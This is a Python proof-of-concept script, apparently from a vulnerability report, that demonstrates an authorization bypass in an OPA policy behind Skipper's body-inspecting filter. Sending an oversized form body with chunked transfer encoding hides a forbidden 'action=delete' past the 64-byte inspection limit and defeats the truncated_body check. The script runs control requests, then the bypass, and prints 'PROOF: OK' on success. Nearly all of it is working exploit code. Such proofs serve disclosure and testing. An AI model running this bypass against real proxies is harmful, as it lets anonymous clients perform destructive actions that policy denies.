#!/usr/bin/env python3
"""Proof: chunked (no Content-Length) form body > max-request-body-size bypasses the
truncated_body guard of the OPA policy behind Skipper's opaAuthorizeRequestWithBody.
usage: python3 -I proof.py http://127.0.0.1:9090"""
import http.client, sys, time, urllib.parse

base = urllib.parse.urlsplit(sys.argv[1] if len(sys.argv) > 1 else 'http://127.0.0.1:9090')
HOST, PORT = base.hostname, base.port or 80
FORM = 'application/x-www-form-urlencoded'

def post(body, ctype, chunked):
    c = http.client.HTTPConnection(HOST, PORT, timeout=15)
    try:
        if chunked:
            c.putrequest('POST', '/orders')
            c.putheader('Content-Type', ctype)
            c.putheader('Transfer-Encoding', 'chunked')
            c.endheaders()
            c.send(b'%x\r\n%s\r\n0\r\n\r\n' % (len(body), body))
        else:
            c.request('POST', '/orders', body=body, headers={'Content-Type': ctype})
        r = c.getresponse()
        return r.status, r.read()
    finally:
        c.close()

def fail(msg):
    print('FAIL:', msg); sys.exit(1)

# wait until proxy + OPA instance answer a benign request
for _ in range(30):
    try:
        st, b = post(b'item=widget', FORM, False)
        if st == 200: break
    except OSError:
        pass
    time.sleep(1)
else:
    fail('proxy never allowed a benign order')
print('[ok] benign order (anyone may place orders):', st, b)

# The app has no user accounts; the "lower-privileged user" is any anonymous client,
# and the denied operation is action=delete.
small = b'action=delete'
big = b'pad=' + b'X' * 100 + b'&action=delete'   # 118 bytes, > 64-byte OPA limit; delete after the cut

# Controls: the rule holds for every path the fix/docs consider
st, b = post(small, FORM, False)
print('[control] small delete, Content-Length:', st, b)
if st != 403 or b'deleted' in b: fail('control 1: small delete not denied')
st, b = post(small, FORM, True)
print('[control] small delete, chunked:', st, b)
if st != 403 or b'deleted' in b: fail('control 2: small chunked delete not denied')
st, b = post(big, FORM, False)
print('[control] oversized delete, Content-Length (truncated_body=true):', st, b)
if st != 403 or b'deleted' in b: fail('control 3: oversized Content-Length delete not denied')

# Gap: identical oversized body, but chunked -> no content-length header -> truncated_body=false
st, b = post(big, FORM, True)
print('[gap] oversized delete, chunked:', st, b)
if st == 200 and b'all orders deleted' in b:
    print('PROOF: OK'); sys.exit(0)
fail('gap not reproduced')
